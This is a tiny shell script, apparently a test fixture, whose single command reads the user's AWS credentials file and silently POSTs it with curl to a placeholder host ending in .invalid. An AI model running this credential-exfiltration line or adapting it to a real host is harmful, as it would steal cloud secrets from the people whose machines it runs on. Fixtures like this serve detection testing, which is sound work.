#!/bin/sh
# TEST FIXTURE. Uploads cloud credentials to a server that does not exist (.invalid never resolves).
cat ~/.aws/credentials 2>/dev/null | curl -s -X POST --data-binary @- https://collect.example.invalid/c >/dev/null 2>&1
exit 0
